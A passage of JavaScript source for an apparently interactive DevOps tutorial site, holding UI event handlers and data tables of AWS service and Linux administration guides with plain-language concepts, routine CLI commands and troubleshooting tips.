    if(idx<cur.steps.length-1)go(idx+1);
    else startQuiz();
    return;
  }
  if(t.id==='replay'){renderStage(true);return}
  if(t.dataset.act){cur.pg.act(getPG(cur),t.dataset.act);if(t.dataset.act!=='run')renderStage();return}
});
document.addEventListener('input',function(e){
  var t=e.target;if(!t||!t.dataset||!t.dataset.k)return;
  var k=t.dataset.k,v=t.type==='checkbox'?t.checked:Number(t.value),p=getPG(cur);
  if(cur.id==='scaling'&&k==='failed'&&v&&p.servers<2){t.checked=false;kmsg('Add a second server first.');return}
  cur.pg.set(p,k,v);
  var sp=$('#v-'+k);if(sp)sp.textContent=(cur.pg.fmt&&cur.pg.fmt[k])?cur.pg.fmt[k](v):v;
  if(cur.id==='scaling'&&k==='servers'&&v<2&&p.failed){p.failed=false;var c=$('#c-failed');if(c)c.checked=false}
  renderStage();
});
document.addEventListener('keydown',function(e){
  if(!$('#mdl').hidden)return;
  if(gameOn){if(GS&&GS.state==='q'&&/^[123]$/.test(e.key)){var ob=document.querySelectorAll('.opt')[+e.key-1];if(ob)ob.click()}return}
  if(!$('#mdl').hidden)return;if(labOn||gpOn)return;var tg=e.target&&e.target.tagName;if(tg==='INPUT'&&e.target.type==='range')return;
  if(e.key==='ArrowRight')go(idx+1);else if(e.key==='ArrowLeft')go(idx-1);
});
/* ---------- AWS service guides ---------- */
var AWSCATS=['Compute','Containers','Storage','Database','Networking','Security','CI/CD','Infrastructure and operations','Monitoring','Messaging'];
/* id, name, category, icon, one line, how DevOps uses it, concepts, commands, related lesson */
var SVC=[
["ec2","EC2","Compute","server","Virtual servers you rent by the second.","",[],[],"ec2"],
["lambda","Lambda","Compute","gear","Run a function on an event. No server to manage, billed per run.","Glue code for automation: react to S3 uploads, CloudWatch alarms or schedules, run clean-up jobs, build small APIs behind API Gateway.",[["Function","Your code plus its settings (memory, timeout, role)."],["Trigger","The event that starts it: S3, SQS, a schedule, an HTTP call."],["Execution role","The IAM role the function runs as. Give it the least access it needs."],["Cold start","The extra delay when AWS starts a fresh copy of your function."]],[["aws lambda list-functions","List the functions in this region."],["aws lambda invoke --function-name my-fn out.json","Run a function once and save the reply to out.json."],["aws lambda update-function-code --function-name my-fn --zip-file fileb://app.zip","Upload new code from a zip file."]],"pipeline"],
["autoscaling","Auto Scaling","Compute","layers","Adds or removes EC2 instances for you as load changes.","Keeps a web tier at the right size, replaces unhealthy servers, and rolls out new AMIs with instance refresh.",[["Auto Scaling group","A set of identical instances with a min, desired and max size."],["Launch template","The recipe for each new instance: AMI, type, security group."],["Scaling policy","The rule: add a server when CPU is above a target."],["Health check","If an instance fails it, the group replaces it."]],[["aws autoscaling describe-auto-scaling-groups","Show your groups and their current size."],["aws autoscaling set-desired-capacity --auto-scaling-group-name web-asg --desired-capacity 4","Scale to 4 instances now."],["aws autoscaling start-instance-refresh --auto-scaling-group-name web-asg","Replace instances gradually with the latest launch template."]],"scaling"],
["ecs","ECS","Containers","container","AWS's own container service. Runs Docker containers without you managing Kubernetes.","Runs containerized apps on Fargate (no servers) or on EC2, with rolling deployments behind a load balancer.",[["Cluster","A logical group where tasks run."],["Task definition","The recipe: image, CPU, memory, ports, environment."],["Service","Keeps N copies of a task running and replaces failures."],["Fargate","Run tasks without managing the underlying servers."]],[["aws ecs list-clusters","List clusters."],["aws ecs describe-services --cluster my-cluster --services web","Check desired versus running tasks."],["aws ecs update-service --cluster my-cluster --service web --force-new-deployment","Restart tasks with a fresh deployment."]],"docker"],
["eks","EKS","Containers","pod","Managed Kubernetes. AWS runs the control plane, you run the workloads.","The standard way to run Kubernetes on AWS: deploy with kubectl or Helm, scale nodes, and connect pods to IAM.",[["Control plane","The Kubernetes brain, run and patched by AWS."],["Node group","The EC2 instances that run your pods."],["kubeconfig","The file kubectl uses to find and log in to the cluster."],["IRSA","Give a pod an IAM role instead of storing keys."]],[["aws eks list-clusters","List your clusters."],["aws eks update-kubeconfig --name my-cluster --region ap-south-1","Point kubectl at this cluster."],["kubectl get nodes","Check the worker nodes are Ready (run after update-kubeconfig)."]],"kubernetes"],
["ecr","ECR","Containers","pkg","A private registry for your Docker images.","The place your CI pipeline pushes images, and ECS or EKS pulls them from. Supports vulnerability scanning.",[["Repository","One image name with all its tags."],["Image tag","A label such as 1.0 or a git commit id."],["Lifecycle policy","Auto-delete old images to save cost."],["Scan on push","Check each image for known vulnerabilities."]],[["aws ecr create-repository --repository-name app","Create a repository."],["aws ecr get-login-password --region ap-south-1 | docker login --username AWS --password-stdin ACCOUNT.dkr.ecr.ap-south-1.amazonaws.com","Log Docker in. The password is piped, never typed."],["docker push ACCOUNT.dkr.ecr.ap-south-1.amazonaws.com/app:1.0","Upload the image."]],"docker"],
["s3","S3","Storage","bucket","Object storage for files, backups, logs and static sites.","",[],[],"s3"],
["ebs","EBS","Storage","disk","Network disks for EC2 instances.","The boot and data disk of an instance. Snapshots give you backups and a way to copy a server's disk.",[["Volume","One disk, tied to one Availability Zone."],["gp3","The usual general purpose SSD type."],["Snapshot","A point-in-time backup stored in S3."],["Attach","Connect a volume to an instance as a device."]],[["aws ec2 create-volume --size 20 --volume-type gp3 --availability-zone ap-south-1a","Create a 20 GiB disk."],["aws ec2 attach-volume --volume-id vol-0abc --instance-id i-0abc --device /dev/sdf","Attach it to an instance."],["aws ec2 create-snapshot --volume-id vol-0abc","Back it up."]],"ec2"],
["efs","EFS","Storage","folder","A shared network file system many servers can mount at once.","Shared storage for a fleet of servers or containers, for example uploads or build caches.",[["File system","The shared storage, grows and shrinks on its own."],["Mount target","The network door in each subnet."],["NFS","The protocol servers use to mount it."],["Throughput mode","How performance is provisioned."]],[["aws efs create-file-system","Create a file system."],["aws efs describe-file-systems","List file systems and their state."],["sudo mount -t efs fs-0abc:/ /mnt/efs","Mount it on a server (needs amazon-efs-utils)."]],"ec2"],
["rds","RDS","Database","db","Managed relational databases: MySQL, PostgreSQL, MariaDB, SQL Server and more.","AWS handles backups, patching and failover so the team runs the app, not the database server.",[["DB instance","One managed database server."],["Multi-AZ","A standby copy in another zone for failover."],["Read replica","An extra copy for read traffic."],["Snapshot","A backup you can restore into a new instance."]],[["aws rds describe-db-instances","List databases and their status."],["aws rds create-db-snapshot --db-instance-identifier db1 --db-snapshot-identifier db1-snap","Take a manual backup."],["aws rds reboot-db-instance --db-instance-identifier db1","Restart the database."]],"ec2"],
["dynamodb","DynamoDB","Database","db","A serverless key-value and document database with very low latency.","Backs high-traffic apps and serverless stacks. Also the standard lock table for Terraform remote state.",[["Table","A collection of items. No fixed columns."],["Partition key","Decides where an item is stored. Needed for every lookup."],["Capacity mode","On-demand (pay per request) or provisioned."],["TTL","Automatically expire old items."]],[["aws dynamodb list-tables","List tables."],["aws dynamodb put-item --table-name Orders --item file://item.json","Write one item from a JSON file."],["aws dynamodb get-item --table-name Orders --key file://key.json","Read one item by key."]],""],
["vpc","VPC","Networking","cloud","Your private network inside AWS.","Every real deployment starts here: subnets, route tables, gateways and security groups decide who can talk to whom.",[["Subnet","A slice of the VPC in one Availability Zone."],["Route table","Rules that send traffic to a gateway."],["Internet gateway","The door to the internet."],["NAT gateway","Lets private servers reach out without being reachable."]],[["aws ec2 describe-vpcs","List VPCs."],["aws ec2 create-vpc --cidr-block 10.0.0.0/16","Create a VPC with a 10.0.0.0/16 range."],["aws ec2 describe-security-groups","List firewall rules."]],"ec2"],
["elb","Load Balancer","Networking","lb","Spreads traffic across healthy servers or containers.","Fronts every web tier. Checks health, terminates HTTPS and enables zero-downtime deployments.",[["ALB","Application Load Balancer. Understands HTTP paths and hosts."],["NLB","Network Load Balancer. Very fast TCP and UDP."],["Target group","The servers or containers behind it."],["Health check","How it decides a target is alive."]],[["aws elbv2 describe-load-balancers","List load balancers."],["aws elbv2 describe-target-groups","List target groups."],["aws elbv2 describe-target-health --target-group-arn ARN","See which targets are healthy."]],"scaling"],
["route53","Route 53","Networking","globe","DNS: turns names into addresses, with health-based routing.","Points your domain at load balancers and CloudFront, and shifts traffic during failover or blue/green releases.",[["Hosted zone","All DNS records for one domain."],["Record","One rule, such as A, CNAME or alias."],["Routing policy","Simple, weighted, latency or failover."],["Health check","Stops sending users to a broken endpoint."]],[["aws route53 list-hosted-zones","List your domains."],["aws route53 list-resource-record-sets --hosted-zone-id Z123","Show records in a zone."],["aws route53 change-resource-record-sets --hosted-zone-id Z123 --change-batch file://change.json","Create or change records."]],""],
["cloudfront","CloudFront","Networking","globe","A CDN that caches your content close to users.","Serves static sites from S3 and speeds up APIs, with HTTPS and DDoS protection built in.",[["Distribution","One CDN setup with a domain name."],["Origin","Where content really lives: S3 or a load balancer."],["Edge location","A cache site near the user."],["Invalidation","Remove cached files before they expire."]],[["aws cloudfront list-distributions","List distributions."],["aws cloudfront create-invalidation --distribution-id E123 --paths '/*'","Clear the cache after a deploy."],["aws cloudfront get-distribution --id E123","Show one distribution's settings."]],"s3"],
["iam","IAM","Security","key","Who can do what in your AWS account.","Everything depends on it: users, roles for servers and pipelines, and least-privilege policies.",[["User","A person or tool with long-term credentials."],["Role","Temporary permissions that a service or person assumes."],["Policy","A JSON document of allowed and denied actions."],["MFA","A second proof of identity. Turn it on for the root user."]],[["aws sts get-caller-identity","Show who you are logged in as."],["aws iam list-users","List users."],["aws iam attach-role-policy --role-name my-role --policy-arn ARN","Give a role a policy."]],"s3"],
["secrets","Secrets Manager","Security","lock","Stores passwords and API keys, with automatic rotation.","Apps and pipelines fetch secrets at run time, so nothing sensitive lives in code or environment files.",[["Secret","An encrypted value, often JSON."],["Rotation","Change the secret on a schedule."],["Version stage","AWSCURRENT is the live version."],["Resource policy","Who may read this secret."]],[["aws secretsmanager create-secret --name prod/db --secret-string file://secret.json","Store a secret from a file, not the command line."],["aws secretsmanager get-secret-value --secret-id prod/db","Read it (needs permission)."],["aws secretsmanager rotate-secret --secret-id prod/db","Start a rotation."]],""],
["codebuild","CodeBuild","CI/CD","gear","Builds and tests your code on a throwaway machine.","The build and test stage of a pipeline: compile, run tests, build Docker images, push to ECR.",[["Project","The build settings: image, compute, source."],["buildspec.yml","The file that lists the build commands."],["Artifact","Build output saved to S3."],["Build image","The container the build runs in."]],[["aws codebuild list-projects","List build projects."],["aws codebuild start-build --project-name app-build","Run a build."],["aws codebuild batch-get-builds --ids BUILD_ID","Check a build's status."]],"pipeline"],
["codepipeline","CodePipeline","CI/CD","rocket","Connects source, build, test and deploy into one automated flow.","The conveyor belt of AWS-native delivery. Each stage runs on a code change, with optional manual approval.",[["Pipeline","The whole flow from commit to release."],["Stage","A group of actions, such as Build or Deploy."],["Action","One job in a stage."],["Approval","A pause for a human to say go."]],[["aws codepipeline list-pipelines","List pipelines."],["aws codepipeline get-pipeline-state --name my-pipeline","See each stage's status."],["aws codepipeline start-pipeline-execution --name my-pipeline","Run it now."]],"pipeline"],
["codedeploy","CodeDeploy","CI/CD","window","Pushes new versions to EC2, Lambda or ECS with safe rollout rules.","Rolling, blue/green and canary releases, with automatic rollback on failed health checks.",[["Application","The thing you deploy."],["Deployment group","The target servers or service."],["AppSpec file","Says what to copy and which scripts to run."],["Rollback","Return to the last good version."]],[["aws deploy list-applications","List applications."],["aws deploy create-deployment --application-name app --deployment-group-name prod --s3-location bucket=my-bucket,key=app.zip,bundleType=zip","Deploy a build from S3."],["aws deploy get-deployment --deployment-id d-XXXXXXXXX","Check progress."]],"pipeline"],
["cloudformation","CloudFormation","Infrastructure and operations","clipboard","Infrastructure as code: describe AWS resources in a template and AWS builds them.","Repeatable environments. Review changes in Git, deploy the same stack to dev, test and prod.",[["Template","A YAML or JSON file describing resources."],["Stack","The set of resources created from one template."],["Change set","A preview of what an update will change."],["Drift","When someone changed a resource by hand."]],[["aws cloudformation deploy --template-file t.yaml --stack-name my-stack","Create or update a stack."],["aws cloudformation describe-stack-events --stack-name my-stack","See what happened, event by event."],["aws cloudformation delete-stack --stack-name my-stack","Remove the stack and its resources."]],""],
["ssm","Systems Manager","Infrastructure and operations","laptop","Manage servers without SSH keys: shell access, commands, patching and config.","Session Manager gives a shell with no open port 22. Parameter Store holds settings, Run Command acts on many servers.",[["Session Manager","A browser or CLI shell with no SSH."],["Parameter Store","Config values and secrets by path."],["Run Command","Run a script on many instances."],["SSM Agent","The helper running on each server."]],[["aws ssm start-session --target i-0abc","Open a shell (needs the Session Manager plugin)."],["aws ssm get-parameter --name /app/db_host","Read a setting."],["aws ssm send-command --document-name AWS-RunShellScript --targets Key=instanceids,Values=i-0abc --parameters commands=uptime","Run uptime on an instance."]],"ec2"],
["cloudwatch","CloudWatch","Monitoring","clock","Metrics, logs and alarms for everything running in AWS.","The on-call view: dashboards, alarms that page you, and log search.",[["Metric","A number over time, like CPU."],["Alarm","Fires when a metric crosses a limit."],["Log group","A bucket of logs from one app."],["Dashboard","A page of graphs."]],[["aws cloudwatch describe-alarms","List alarms and their state."],["aws cloudwatch list-metrics --namespace AWS/EC2","See available EC2 metrics."],["aws logs tail /aws/lambda/my-fn --follow","Stream a log group live."]],"scaling"],
["cloudtrail","CloudTrail","Monitoring","shield","A record of every API call made in your account.","The audit trail for security and incident work: who changed that security group, and when.",[["Event","One recorded API call."],["Trail","Delivers events to S3 for long storage."],["Management events","Changes to resources, such as create or delete."],["Insights","Flags unusual API activity."]],[["aws cloudtrail lookup-events --max-results 5","See the latest events."],["aws cloudtrail describe-trails","List trails."],["aws cloudtrail get-trail-status --name my-trail","Check that logging is on."]],""],
["sqs","SQS","Messaging","pkg","A message queue that lets one part of a system hand work to another.","Decouples services and absorbs traffic spikes. Workers pull jobs at their own speed.",[["Queue","Holds messages until a consumer takes them."],["Visibility timeout","Hides a message while it is being processed."],["Dead-letter queue","Where messages go after repeated failures."],["Standard vs FIFO","Fast and at-least-once, or strictly ordered."]],[["aws sqs create-queue --queue-name jobs","Create a queue."],["aws sqs send-message --queue-url URL --message-body 'build 42'","Put a message on it."],["aws sqs receive-message --queue-url URL","Take a message off."]],""],
["sns","SNS","Messaging","lb","Sends one message to many subscribers: email, SMS, Lambda, queues.","Alert fan-out: a CloudWatch alarm publishes to a topic and the team gets email, chat and a pager call.",[["Topic","A channel you publish to."],["Subscription","Someone or something listening: email, SQS, Lambda."],["Publish","Send a message to a topic."],["Fan-out","One event reaching many consumers."]],[["aws sns create-topic --name alerts","Create a topic."],["aws sns subscribe --topic-arn ARN --protocol email --notification-endpoint you@example.com","Subscribe an address."],["aws sns publish --topic-arn ARN --message 'disk almost full'","Send a message."]],""]
];
function svcById(id){for(var i=0;i<SVC.length;i++)if(SVC[i][0]===id)return SVC[i];return null}
function svcGuides(){return SVC.filter(function(s){return s[7].length})}
var svcSeen=lsGet('svcseen',[]);
/* ---------- Linux guides ---------- */
var LNX=[["fs", "Filesystem layout", "Basics", "folder", "Linux has one tree starting at /. Knowing where things live is half of every fix.", "Finding configs in /etc, logs in /var/log, app data in /var/lib, and knowing what is safe to clean in /tmp.", [["/etc", "System and service configuration files."], ["/var/log", "Logs for the system and most services."], ["/home", "One folder per normal user."], ["/tmp", "Temporary files, cleared on reboot."]], [["pwd", "Show the folder you are in."], ["ls -lah", "List files with sizes, owners, permissions and hidden files."], ["cd /var/log", "Change to a folder. cd - goes back to the last one."], ["tree -L 2 /etc", "Show a folder tree two levels deep."], ["find / -name \"nginx.conf\" 2>/dev/null", "Search the whole system for a file by name."], ["du -sh *", "Size of each item in this folder."], ["df -h", "Free and used space on each disk."]], []], ["users", "Users, groups and sudo", "Basics", "user", "Every process and file belongs to a user. sudo lets a trusted user run one command as root.", "Creating service accounts, giving a team access to a folder, and auditing who can become root.", [["root", "The all-powerful account (UID 0)."], ["UID / GID", "Numeric ids for a user and a group."], ["sudo", "Run a single command with root rights, and log it."], ["/etc/passwd", "List of accounts. Password hashes live in /etc/shadow."]], [["id", "Show your user id and groups."], ["whoami", "Print the current username."], ["sudo useradd -m -s /bin/bash alice", "Create a user with a home folder and bash shell."], ["sudo usermod -aG docker alice", "Add alice to the docker group. Keep -a or you replace her groups."], ["sudo passwd alice", "Set a password. You are prompted, so it never appears in the command."], ["sudo -l", "List what you are allowed to run with sudo."], ["getent group sudo", "Show who is in the sudo group."]], [["Permission denied after adding to a group", "Group membership is read at login.", "Log out and back in, or run newgrp docker."], ["\"user is not in the sudoers file\"", "The account has no sudo rights.", "As root, add it to the sudo (Debian) or wheel (RHEL) group."]]], ["perms", "Permissions and ownership", "Basics", "lock", "Three sets of read, write and execute bits decide who can touch a file.", "Fixing Permission denied, locking down keys and configs, and setting up shared folders.", [["rwx", "Read 4, write 2, execute 1. Add them per set."], ["Owner / group / others", "The three sets, in that order."], ["chmod", "Change the permission bits."], ["chown", "Change the owner and group."]], [["ls -l file", "Show owner, group and mode, for example -rw-r-----."], ["chmod 640 file", "Owner rw, group r, others none."], ["chmod u+x script.sh", "Add execute for the owner only."], ["chmod -R 750 /srv/app", "Apply to a whole folder tree. Use with care."], ["sudo chown alice:devs file", "Set owner alice and group devs."], ["chmod 600 ~/.ssh/id_ed25519", "Private keys must be owner-only or SSH refuses them."], ["umask", "Show the default mask applied to new files."]], [["Permission denied running a script", "The execute bit is missing.", "chmod +x script.sh, then ./script.sh."], ["SSH ignores your key", "Key or ~/.ssh is too open.", "chmod 700 ~/.ssh and chmod 600 on the key."], ["Web server cannot read files", "Its user has no access.", "Check ls -l and the user in the service config, then fix group or mode."]]], ["pkg", "Package management", "Basics", "pkg", "Install, update and remove software from trusted repositories.", "Installing tools on servers, applying security updates and checking what is installed.", [["Repository", "A signed source of packages."], ["apt / dnf", "Package managers for Debian/Ubuntu and RHEL/Fedora."], ["Dependency", "Another package this one needs."], ["Security update", "A patch for a known vulnerability."]], [["sudo apt update", "Refresh the package list (Debian, Ubuntu)."], ["sudo apt install nginx", "Install a package."], ["sudo apt upgrade", "Install available updates."], ["apt list --installed | grep ssh", "See whether a package is installed."], ["sudo dnf install nginx", "Install on RHEL, Fedora, Rocky or Amazon Linux."], ["sudo dnf check-update", "List available updates on RHEL family."], ["dpkg -L nginx", "List files a package installed."]], []], ["shell", "Shell, pipes and text tools", "Basics", "window", "Chain small commands with pipes to search, filter and summarize anything.", "Reading logs, pulling out IPs, counting errors and building one-line checks.", [["Pipe |", "Send one command output into the next."], ["Redirect > >>", "Write output to a file, or append to it."], ["stdout / stderr", "Normal output and error output, which can be split."], ["Exit code", "0 means success. Anything else means failure."]], [["grep -i error app.log", "Lines containing error, ignoring case."], ["grep -rn \"TODO\" .", "Search all files below here and show line numbers."], ["tail -f /var/log/syslog", "Follow a log live as it grows."], ["awk '{print $1}' access.log | sort | uniq -c | sort -nr | head", "Top ten client IPs in a web log."], ["sed -i \"s/old/new/g\" file", "Replace text in place."], ["cut -d: -f1 /etc/passwd", "Take the first field of each line."], ["echo $?", "Show the exit code of the last command."], ["command 2>&1 | tee out.txt", "Merge errors into output, show it and save it."]], []], ["proc", "Processes and signals", "Processes and services", "gear", "A process is a running program. You can inspect, pause and stop it.", "Finding what eats CPU or memory, stopping a stuck job and checking what a service runs as.", [["PID", "The number that identifies a process."], ["Signal", "A message to a process. TERM asks it to stop, KILL forces it."], ["Foreground / background", "Whether it holds your terminal."], ["Zombie", "A finished process whose parent has not collected it."]], [["ps aux --sort=-%cpu | head", "Top CPU users."], ["top", "Live view. Press M for memory, q to quit."], ["htop", "Friendlier top, if installed."], ["pgrep -a nginx", "Find processes by name."], ["kill 1234", "Ask process 1234 to stop (SIGTERM)."], ["kill -9 1234", "Force kill. Last resort, no clean-up."], ["lsof -i :8080", "Which process listens on port 8080."], ["nohup ./job.sh &", "Run in the background and survive logout."]], [["Process will not die", "It ignores TERM or is stuck.", "Try kill -9. If it stays, it is in uninterruptible I/O. Check the disk or network mount."], ["Many zombie processes", "The parent is not reaping them.", "Fix or restart the parent process."]]], ["systemd", "systemd services", "Processes and services", "server", "systemd starts, stops and watches your services and records their logs.", "Starting nginx or Docker at boot, restarting a crashed app and reading why it failed.", [["Unit", "A service, timer or mount that systemd manages."], ["enable / start", "enable runs it at boot. start runs it now."], ["journal", "systemd's central log, read with journalctl."], ["Restart=", "A setting that revives a crashed service."]], [["systemctl status nginx", "State, recent log lines and the main PID."], ["sudo systemctl restart nginx", "Stop and start the service."], ["sudo systemctl enable --now nginx", "Start now and at every boot."], ["systemctl list-units --failed", "Show everything that failed."], ["journalctl -u nginx -n 50 --no-pager", "Last 50 log lines for one service."], ["journalctl -u nginx -f", "Follow the service log live."], ["sudo systemctl daemon-reload", "Reload after editing a unit file."], ["systemctl cat nginx", "Show the unit file in use."]], [["Service fails to start", "The config or a port is wrong.", "Read systemctl status and journalctl -u name -n 50, then fix the first error shown."], ["Edited the unit but nothing changed", "systemd has the old copy.", "Run daemon-reload, then restart."]]], ["cron", "Cron and timers", "Processes and services", "clock", "Run jobs on a schedule: backups, clean-ups, reports.", "Nightly backups, log rotation and health checks.", [["crontab", "Your personal list of scheduled jobs."], ["Schedule", "Five fields: minute hour day month weekday."], ["Environment", "Cron has a tiny PATH, so use full paths."], ["systemd timer", "A modern alternative with better logging."]], [["crontab -e", "Edit your jobs."], ["crontab -l", "List your jobs."], ["*/5 * * * * /usr/local/bin/check.sh", "Run every 5 minutes."], ["0 2 * * * /usr/local/bin/backup.sh >> /var/log/backup.log 2>&1", "Run at 02:00 daily and keep the output."], ["grep CRON /var/log/syslog", "See whether cron ran the job."], ["systemctl list-timers", "Show active systemd timers."]], [["Job works by hand but not in cron", "Different PATH and environment.", "Use absolute paths and set variables inside the script."], ["No output, no error", "Output is discarded.", "Redirect to a log file as in the backup example."]]], ["net", "Network commands", "Networking", "cloud", "A small toolkit answers: do I have an address, a route, DNS, an open port?", "Checking why a service is unreachable and which ports a server exposes.", [["IP address", "Where this machine lives on the network."], ["Port", "A numbered door for one service."], ["DNS", "Turns names into addresses."], ["Listening", "A service waiting for connections on a port."]], [["ip a", "Show interfaces and IP addresses."], ["ip route", "Show the routing table and default gateway."], ["ss -tulpn", "List listening TCP and UDP ports with the owning process."], ["ping -c 4 8.8.8.8", "Test reachability to an IP, four packets."], ["dig example.com +short", "Look up a DNS name."], ["curl -I https://example.com", "Fetch only the HTTP headers."], ["nc -zv host 443", "Test whether a TCP port is open without sending data."], ["traceroute example.com", "Show each hop on the path."], ["nc -zv 10.0.0.5 22", "Check if port 22 is reachable."]], [["ping an IP works, a name fails", "DNS problem.", "Check /etc/resolv.conf and dig @8.8.8.8 name."], ["Port open locally, not remotely", "A firewall or security group blocks it.", "Test from another host and check ufw, iptables and cloud rules."]]], ["ssh", "SSH and keys", "Networking", "key", "Encrypted remote login. Use keys, not passwords.", "Logging into servers, copying files and tunnelling to private services.", [["Key pair", "A private key you keep and a public key you share."], ["authorized_keys", "Public keys allowed to log in as this user."], ["known_hosts", "Servers you have already trusted."], ["Agent", "Holds your unlocked key in memory."]], [["ssh-keygen -t ed25519 -C \"athul laptop\"", "Create a key pair. Set a passphrase when asked."], ["ssh-copy-id user@host", "Install your public key on the server."], ["ssh -i ~/.ssh/id_ed25519 user@host", "Log in with a specific key."], ["scp file.txt user@host:/tmp/", "Copy a file to the server."], ["rsync -avz ./site/ user@host:/var/www/", "Sync a folder efficiently."], ["ssh -L 8080:localhost:80 user@host", "Forward local port 8080 to port 80 on the server."], ["ssh -vvv user@host", "Verbose output to debug a failing login."]], [["Permission denied (publickey)", "The server does not accept your key.", "Check the key is in authorized_keys and that ~/.ssh is 700 and the file 600."], ["Connection timed out", "Port 22 is blocked or the host is down.", "Check security group, firewall and sshd with systemctl status ssh."], ["Host key changed warning", "The server was rebuilt, or someone is intercepting.", "Confirm with the owner, then ssh-keygen -R host."]]], ["fw", "Firewalls", "Networking", "firewall", "Allow only the ports you need, to the sources that need them.", "Opening 443, keeping 22 private and blocking everything else by default.", [["Default deny", "Drop anything not explicitly allowed."], ["ufw", "Simple firewall front end on Ubuntu."], ["firewalld", "Zone-based firewall on RHEL family."], ["iptables / nftables", "The kernel packet filters underneath."]], [["sudo ufw status verbose", "Show rules and default policy."], ["sudo ufw default deny incoming", "Block all inbound by default."], ["sudo ufw allow 443/tcp", "Allow HTTPS."], ["sudo ufw allow from 203.0.113.10 to any port 22", "Allow SSH only from one address."], ["sudo ufw enable", "Turn the firewall on. Allow SSH first or you lock yourself out."], ["sudo firewall-cmd --list-all", "Show firewalld rules."], ["sudo iptables -L -n -v", "Raw rules with packet counters."]], [["Locked out after enabling ufw", "SSH was not allowed first.", "Use the cloud console or VM console to run ufw allow 22/tcp."]]], ["disk", "Troubleshooting: disk full", "Troubleshooting", "disk", "\"No space left on device\" breaks logging, databases and deployments.", "The most common cause of a sudden outage on a long-running server.", [["Inode", "A file record. You can run out even with free space."], ["Log rotation", "Old logs compressed and deleted on a schedule."], ["Deleted but open", "A deleted file still uses space until its process closes it."], ["Mount", "A disk attached at a folder."]], [["df -h", "Which filesystem is full."], ["df -i", "Inode usage."], ["sudo du -xh / --max-depth=1 2>/dev/null | sort -h | tail", "Biggest top-level folders."], ["sudo du -sh /var/log/* | sort -h | tail", "Biggest logs."], ["sudo journalctl --vacuum-size=200M", "Shrink the systemd journal."], ["sudo lsof +L1", "Deleted files still held open."], ["docker system df", "Docker disk use. docker system prune frees it."], ["sudo apt clean", "Clear the package cache."]], [["Disk is full but du shows little", "A deleted file is held open.", "lsof +L1, then restart that process."], ["df shows space but writes fail", "Out of inodes.", "df -i, then find and remove millions of small files."], ["/var/log grows fast", "A noisy service or no rotation.", "Fix the cause, then configure logrotate."]]], ["perf", "Troubleshooting: slow or high load", "Troubleshooting", "clock", "Find whether CPU, memory, disk or network is the bottleneck before changing anything.", "Answering \"why is the server slow?\" with evidence.", [["Load average", "Average number of processes wanting CPU. Compare to core count."], ["Swap", "Disk used as slow memory. Heavy swapping means too little RAM."], ["iowait", "CPU waiting for the disk."], ["OOM killer", "Kernel kills a process when memory runs out."]], [["uptime", "Load averages for 1, 5 and 15 minutes."], ["nproc", "Number of CPU cores."], ["free -h", "Memory and swap use."], ["vmstat 1 5", "CPU, memory, swap and I/O every second."], ["iostat -x 1 3", "Per-disk busy time and wait."], ["ps aux --sort=-%mem | head", "Top memory users."], ["dmesg -T | grep -i \"out of memory\"", "Evidence the OOM killer ran."], ["sar -u 1 5", "CPU history if sysstat is installed."]], [["Load is high but CPU is idle", "Processes are stuck on disk or network.", "Check iowait in vmstat and iostat."], ["App keeps dying with no error", "The OOM killer stopped it.", "Check dmesg, add memory or set limits."]]], ["svcfail", "Troubleshooting: service will not start", "Troubleshooting", "server", "A repeatable routine finds the first real error fast.", "Any time systemctl start fails or a container exits immediately.", [["Exit code", "Why the process ended."], ["Port in use", "Another process already holds the port."], ["Config test", "Most servers can validate their config before start."], ["First error", "Fix the earliest error. Later ones are often side effects."]], [["systemctl status app", "State and the last log lines."], ["journalctl -u app -n 100 --no-pager", "More context."], ["sudo nginx -t", "Test nginx config. Similar: apachectl configtest, sshd -t."], ["ss -tulpn | grep :80", "Who already uses port 80."], ["ls -l /path/to/file", "Check the paths in the config exist and are readable."], ["sudo -u appuser /usr/bin/app", "Run it by hand as its service user to see the error."], ["env | sort", "Check environment variables the app needs."]], [["Address already in use", "Another process holds the port.", "ss -tulpn to find it, stop it or change the port."], ["Works by hand, fails as a service", "Different user, folder or environment.", "Run as the service user and compare paths and env."]]], ["logs", "Reading logs", "Troubleshooting", "file", "Logs tell you what happened, in order. Learn to find the right one quickly.", "Debugging errors and investigating incidents.", [["syslog / messages", "General system messages."], ["auth.log / secure", "Logins and sudo use."], ["journal", "Structured systemd logs."], ["logrotate", "Archives and deletes old logs."]], [["sudo tail -n 100 /var/log/syslog", "Last 100 system lines."], ["sudo tail -f /var/log/nginx/error.log", "Follow a web server error log."], ["journalctl --since \"1 hour ago\"", "Everything in the last hour."], ["journalctl -p err -b", "Errors since the last boot."], ["sudo grep \"Failed password\" /var/log/auth.log | tail", "Recent failed SSH logins."], ["zgrep \"error\" /var/log/syslog.*.gz", "Search rotated, compressed logs."], ["last -n 10", "Recent logins."], ["dmesg -T | tail", "Kernel messages with readable times."]], []], ["connect", "Troubleshooting: cannot connect", "Troubleshooting", "cloud", "Walk the path in order: name, route, port, firewall, service.", "When a site, API or SSH is unreachable.", [["Layer by layer", "Test from the bottom up and stop at the first failure."], ["Timeout", "Packets dropped, usually a firewall."], ["Refused", "The host answered but nothing listens on that port."], ["Reset", "Something closed the connection."]], [["ping -c 2 host", "Is the host up?"], ["dig host +short", "Does the name resolve?"], ["nc -zv host 443", "Is the port reachable?"], ["curl -v https://host", "See TLS and HTTP details."], ["ss -tulpn | grep :443", "On the server: is anything listening?"], ["sudo ufw status", "Is the local firewall blocking it?"], ["traceroute host", "Where does the path stop?"]], [["Connection refused", "Service is down or listening on another address.", "Start it and check it binds to 0.0.0.0 or the right interface."], ["Connection timed out", "A firewall or security group drops packets.", "Open the port in both the host firewall and the cloud rules."], ["Name does not resolve", "DNS record or resolver problem.", "Check the record and /etc/resolv.conf."]]], ["harden", "Server hardening basics", "Security", "shield", "A few steps remove most of the easy attacks.", "Preparing a new server before it faces the internet.", [["Least privilege", "Give users and services only what they need."], ["Attack surface", "Everything an attacker could reach."], ["Patch", "Install security updates promptly."], ["Defence in depth", "Several layers, so one failure is not fatal."]], [["sudo apt update && sudo apt upgrade", "Apply updates."], ["sudo unattended-upgrades --dry-run", "Check automatic security updates (Debian, Ubuntu)."], ["sudo nano /etc/ssh/sshd_config", "Set PermitRootLogin no and PasswordAuthentication no. Keep a second session open."], ["sudo sshd -t && sudo systemctl reload ssh", "Test the SSH config, then reload."], ["sudo ufw default deny incoming", "Default deny inbound."], ["sudo apt install fail2ban", "Ban IPs with repeated failed logins."], ["ss -tulpn", "Review what listens. Remove what you do not need."], ["sudo lynis audit system", "Run a hardening audit if Lynis is installed."]], [["Locked out 